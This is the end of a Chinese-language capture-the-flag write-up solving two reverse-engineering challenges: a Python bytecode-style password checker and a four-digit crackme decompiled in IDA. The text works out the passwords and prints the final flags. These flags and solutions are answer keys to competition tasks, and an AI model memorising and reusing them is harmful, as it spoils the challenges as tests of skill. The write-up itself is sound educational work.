 37, 20, 45, 91, 74, 72, 135, 33, 57, 43, 87,
 99, 147, 53]
v5 = [80, 120, 118, 75, 75, 107, 39]
s = base64.b64decode(input("please input:")).decode()
A = list(s)
v1 = 0
v4 = 0
v7 = 0
while v1 < len(v0):
    num = cal(v0[v1])
    if num == 0:
        A[v7] = chr(ord(A[v7]) ^ v7)
    elif num == 1:
        pass
    if v4 < len(A):
        v4 += 1
    elif num == 2:
        v5[v4] = v5[v4] ^ v4
        v4 += 1
    elif num == 3:
        if v5[v7] == ord(A[v7]):
            v7 += 1
    elif num == 4:
        if v4 == v7:
            print("your password is right")
            md5 = hashlib.md5(s.encode()).hexdigest()
            print("flag is SeBaFi{" + md5 + "}")
        else:
            print("your password is wrong")
        break
    elif num == 5:
        if v4 != len(v5):
            v1 = len(v0) - 3
    else:
        v4 = 0
    v1 += 1
```

然后你就发现这个缩进有坑,但只报错`v5[v4] = v5[v4] ^ v4`
改一下`num == 5`的缩进

```python
elif num == 5:
    if v4 != len(v5):
        v1 = len(v0) - 3
    else:
        v4 = 0
```

函数`cal`计算1,3,5,6,8位的1的个数
v5[0] = 80 ^ 0 = 80 -> P
v5[1] = 120 ^ 1 = 121 -> y
v5[2] = 118 ^ 2 = 116 -> t
v5[3] = 75 ^ 3 = 72 -> H
v5[4] = 75 ^ 4 = 79 -> O
v5[5] = 107 ^ 5 = 110 -> n
v5[6] = 39 ^ 6 = 33 -> !
枚举一下

```
[ 0] num=1: v4++ -> 1
[ 1] num=1: v4++ -> 2
[ 2] num=1: v4++ -> 3
[ 3] num=1: v4++ -> 4
[ 4] num=1: v4++ -> 5
[ 5] num=0: A[0] XOR 0, 累计XOR次数: 1
[ 6] num=0: A[0] XOR 0, 累计XOR次数: 2
[ 7] num=1: v4++ -> 6
[ 8] num=1: v4++ -> 7
[10] num=5: v4(7) == len(7), v4=0
[11] num=2: v5[0] XOR 0, v4++ -> 1
[12] num=0: A[0] XOR 0, 累计XOR次数: 3
[13] num=0: A[0] XOR 0, 累计XOR次数: 4
[14] num=3: 检查 v5[0] == ord(A[0]), v7++ -> 1
[15] num=2: v5[1] XOR 1, v4++ -> 2
[16] num=3: 检查 v5[1] == ord(A[1]), v7++ -> 2
[17] num=2: v5[2] XOR 2, v4++ -> 3
[18] num=3: 检查 v5[2] == ord(A[2]), v7++ -> 3
[19] num=2: v5[3] XOR 3, v4++ -> 4
[20] num=0: A[3] XOR 3, 累计XOR次数: 1
[21] num=0: A[3] XOR 3, 累计XOR次数: 2
[22] num=3: 检查 v5[3] == ord(A[3]), v7++ -> 4
[23] num=2: v5[4] XOR 4, v4++ -> 5
[24] num=3: 检查 v5[4] == ord(A[4]), v7++ -> 5
[25] num=2: v5[5] XOR 5, v4++ -> 6
[26] num=3: 检查 v5[5] == ord(A[5]), v7++ -> 6
[27] num=2: v5[6] XOR 6, v4++ -> 7
[28] num=3: 检查 v5[6] == ord(A[6]), v7++ -> 7
[29] num=4: 检查 v4(7) == v7(7)
```

每个位置的 XOR 次数: [4, 0, 0, 2, 0, 0, 0] ->等同于没变
所有还是`PytHOn!`,其Base64 编码:`UHl0SE9uIQ==`,md5`387ba9b12f7760228a36c008551c4296`

```
SeBaFi{387ba9b12f7760228a36c008551c4296}
```

## four-digit

ppp文件,管他呢,IDA启动
看main函数,F5

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  int v3; // eax
  int v5; // [esp+30h] [ebp-78h]
  char nptr[100]; // [esp+38h] [ebp-70h] BYREF
  unsigned int v7; // [esp+9Ch] [ebp-Ch]

  v7 = __readgsdword(0x14u);
  printf("please input the key:");
  memset(nptr, 0, sizeof(nptr));
  __isoc99_scanf("%s", nptr);
  if ( strlen(nptr) == 4
    && (v3 = atoi(nptr), v5 = v3 % 100 / 10, v3 % 10 + v5 + v3 / 1000 + v3 % 1000 / 100 == 23)
    && v5 / (v3 % 10) == 2
    && v3 % 1000 / 100 - v5 == -1
    && v3 / 1000 % v5 == 3 )
  {
    puts("correct!");
    return 1;
  }
  else
  {
    puts("wrong!");
    return 1;
  }
}
```

strlen(nptr) == 4,4个字符,atoi要求首位不能为0
各个数位之和为23
十位=个位*2
百位=十位-1
千位%十位=3
很容易构造9563,且为唯一解

```
stinger{9563}
```

# 总结

我不理解为什么第一次交flag不行,第二次一样的flag就pass了,我觉得有搞错flag的嫌疑
还有多flag为什么不搞多解,hyw
出题人水平一般,web只有php和flask,有的抄题都没抄明白
没有当时打Geekgame好玩
